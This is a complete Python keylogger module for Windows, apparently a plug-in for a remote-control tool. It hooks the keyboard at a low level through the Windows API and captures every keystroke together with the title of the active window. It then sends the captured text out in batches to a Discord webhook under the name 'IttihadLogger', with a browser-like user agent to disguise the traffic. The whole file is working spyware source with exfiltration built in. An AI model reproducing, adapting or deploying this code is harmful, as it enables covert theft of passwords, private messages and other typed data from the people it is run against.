import ctypes, ctypes.wintypes as wt, threading, time, queue, json, os, urllib.request

NAME = "keylogger"
_LOG = []
_LOCK = threading.Lock()
_QUEUE = queue.Queue()
_STATE = {"running": False, "webhook": "", "tid": 0, "hook": None, "proc": None,
          "last_title": "", "ready": threading.Event(), "err": None}

_user32 = ctypes.WinDLL("user32", use_last_error=True)
_kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)

_user32.GetForegroundWindow.restype = ctypes.c_void_p
_user32.GetWindowTextW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_int]
_user32.GetWindowTextW.restype = ctypes.c_int
_user32.CallNextHookEx.argtypes = [ctypes.c_void_p, ctypes.c_int, ctypes.c_size_t, ctypes.c_void_p]
_user32.CallNextHookEx.restype = ctypes.c_ssize_t
_user32.SetWindowsHookExW.argtypes = [ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint]
_user32.SetWindowsHookExW.restype = ctypes.c_void_p
_user32.UnhookWindowsHookEx.argtypes = [ctypes.c_void_p]
_user32.UnhookWindowsHookEx.restype = ctypes.c_bool
_user32.GetMessageW.argtypes = [ctypes.c_void_p, ctypes.c_void_p, ctypes.c_uint, ctypes.c_uint]
_user32.GetMessageW.restype = ctypes.c_int
_user32.TranslateMessage.argtypes = [ctypes.c_void_p]
_user32.DispatchMessageW.argtypes = [ctypes.c_void_p]
_user32.PostThreadMessageW.argtypes = [wt.DWORD, wt.UINT, ctypes.c_size_t, ctypes.c_ssize_t]
_user32.PostThreadMessageW.restype = wt.BOOL
_user32.GetKeyboardLayout.argtypes = [wt.DWORD]
_user32.GetKeyboardLayout.restype = ctypes.c_void_p
_user32.ToUnicodeEx.argtypes = [wt.UINT, wt.UINT, ctypes.c_void_p, wt.LPWSTR, ctypes.c_int, wt.UINT, ctypes.c_void_p]
_user32.ToUnicodeEx.restype = ctypes.c_int
_kernel32.GetModuleHandleW.argtypes = [ctypes.c_wchar_p]
_kernel32.GetModuleHandleW.restype = ctypes.c_void_p

_VK = {
    0x08: "[BKSP]", 0x09: "[TAB]", 0x0D: "[ENTER]", 0x1B: "[ESC]", 0x20: " ",
    0x25: "[LEFT]", 0x26: "[UP]", 0x27: "[RIGHT]", 0x28: "[DOWN]", 0x2E: "[DEL]",
    0x10: "", 0x11: "", 0x12: "", 0xA0: "", 0xA1: "", 0xA2: "", 0xA3: "", 0xA4: "", 0xA5: "",
    0x14: "[CAPS]", 0x5B: "[WIN]", 0x5C: "[WIN]", 0x5D: "[MENU]", 0x90: "[NUM]",
    0x2C: "[PRTSC]", 0x2D: "[INS]", 0x24: "[HOME]", 0x23: "[END]", 0x21: "[PGUP]", 0x22: "[PGDN]",
    0x13: "[PAUSE]", 0x2A: "", 0x91: "", 0x92: "", 0x93: "", 0x94: "", 0x95: "", 0x96: "",
}


class _KBDLLHOOKSTRUCT(ctypes.Structure):
    _fields_ = [
        ("vkCode", wt.DWORD), ("scanCode", wt.DWORD), ("flags", wt.DWORD),
        ("time", wt.DWORD), ("dwExtraInfo", ctypes.c_void_p),
    ]


def _post(text):
    url = _STATE.get("webhook") or ""
    if not url or not text:
        return False
    payload = json.dumps({"username": "IttihadLogger", "content": text[:1950]}).encode("utf-8")
    req = urllib.request.Request(url, data=payload, headers={
        "Content-Type": "application/json", "User-Agent": "Mozilla/5.0"})
    try:
        with urllib.request.urlopen(req, timeout=6) as r:
            if r.status == 429:
                time.sleep(2.5)
            return r.status in (200, 204)
    except Exception:
        return False


def _sender():
    buf = []
    last_flush = time.time()
    while _STATE["running"] or not (_QUEUE.empty() and not buf):
        try:
            item = _QUEUE.get(timeout=0.25)
            buf.append(item)
        except queue.Empty:
            pass
        now = time.time()
        if buf and (len("".join(buf)) >= 12 or now - last_flush >= 1.5):
            chunk, buf = "".join(buf), []
            while chunk:
                piece, chunk = chunk[:1900], chunk[1900:]
                _post(piece)
            last_flush = now
        if not _STATE["running"] and _QUEUE.empty() and buf:
            piece, buf = "".join(buf), []
            _post(piece[:1950])
        if not _STATE["running"] and _QUEUE.empty() and not buf:
            break


def _title():
    try:
        hwnd = _user32.GetForegroundWindow()
        if not hwnd:
            return ""
        buf = ctypes.create_unicode_buffer(256)
        _user32.GetWindowTextW(hwnd, buf, 256)
        return buf.value.strip()
    except Exception:
        return ""


def _translate(vk, scan):
    try:
        state = (ctypes.c_ubyte * 256)()
        if _user32.GetAsyncKeyState(0x10) & 0x8000:
            state[0x10] = 0x80
        if _user32.GetKeyState(0x14) & 0x0001:
            state[0x14] = 0x01
        alt = bool(_user32.GetAsyncKeyState(0x12) & 0x8000)
        buf = ctypes.create_unicode_buffer(8)
        n = _user32.ToUnicodeEx(vk, scan, ctypes.byref(state), buf, 8, 0,
                                _user32.GetKeyboardLayout(0))
        if n > 0:
            if alt:
                return ""
            return buf.value[:n]
    except Exception:
        pass
    return None


def _hook():
    hook_proc = ctypes.WINFUNCTYPE(ctypes.c_ssize_t, ctypes.c_int, ctypes.c_size_t, ctypes.c_void_p)
    pm = ctypes.POINTER(_KBDLLHOOKSTRUCT)

    def callback(nCode, wParam, lParam):
        if nCode == 0 and wParam in (0x0100, 0x0104):
            try:
                info = ctypes.cast(lParam, pm).contents
                vk, scan = info.vkCode, info.scanCode
                title = _title()
                if title and title != _STATE["last_title"]:
                    _STATE["last_title"] = title
                    _QUEUE.put(f"\n[{title}]\n")
                if vk in _VK:
                    ch = _VK[vk]
                else:
                    ch = _translate(vk, scan)
                    if ch is None:
                        ch = f"[{vk:02X}]"
                if ch:
                    with _LOCK:
                        _LOG.append(ch)
                        if len(_LOG) > 50000:
                            del _LOG[:10000]
                    _QUEUE.put(ch)
            except Exception:
                pass
        return _user32.CallNextHookEx(None, nCode, wParam, lParam)

    proc = hook_proc(callback)
    _STATE["proc"] = proc
    _STATE["tid"] = _kernel32.GetCurrentThreadId()
    handle = _user32.SetWindowsHookExW(13, ctypes.cast(proc, ctypes.c_void_p),
                                       _kernel32.GetModuleHandleW(None), 0)
    if not handle:
        _STATE["err"] = f"SetWindowsHookEx failed ({ctypes.get_last_error()})"
        _STATE["running"] = False
        _STATE["ready"].set()
        return
    _STATE["hook"] = handle
    _STATE["ready"].set()
    msg = wt.MSG()
    while _STATE["running"] and _user32.GetMessageW(ctypes.byref(msg), None, 0, 0) > 0:
        _user32.TranslateMessage(ctypes.byref(msg))
        _user32.DispatchMessageW(ctypes.byref(msg))
    try:
        _user32.UnhookWindowsHookEx(handle)
    except Exception:
        pass
    _STATE["hook"] = None


def start(args=None):
    webhook = " ".join(args or []).strip()
    if not webhook or "/api/webhooks/" not in webhook:
        return {"ok": False, "error": "usage: keylogger <discord webhook url>"}
    _STATE["webhook"] = webhook
    if _STATE["running"] and _STATE.get("hook"):
        return {"ok": True, "output": "[+] keylogger already running, webhook updated"}
    _STATE["running"] = True
    _STATE["last_title"] = ""
    _STATE["err"] = None
    _STATE["hook"] = None
    _STATE["ready"].clear()
    threading.Thread(target=_sender, daemon=True).start()
    threading.Thread(target=_hook, daemon=True).start()
    _STATE["ready"].wait(3.0)
    if not _STATE.get("hook"):
        _STATE["running"] = False
        return {"ok": False, "error": _STATE.get("err") or "hook install failed"}
    return {"ok": True, "output": "[+] keylogger active -> webhook"}


def dump(args=None):
    with _LOCK:
        return "".join(_LOG)


def stop(args=None):
    _STATE["running"] = False
    try:
        tid = _STATE.get("tid")
        if tid:
            _user32.PostThreadMessageW(tid, 0x0012, 0, 0)
    except Exception:
        pass
    return "[+] keylogger stopped"


def clear(args=None):
    with _LOCK:
        n = len(_LOG)
        _LOG.clear()
    return f"[+] cleared {n} keys"


COMMANDS = {"keylogger": start, "keylog_dump": dump, "keylog_stop": stop, "keylog_clear": clear}
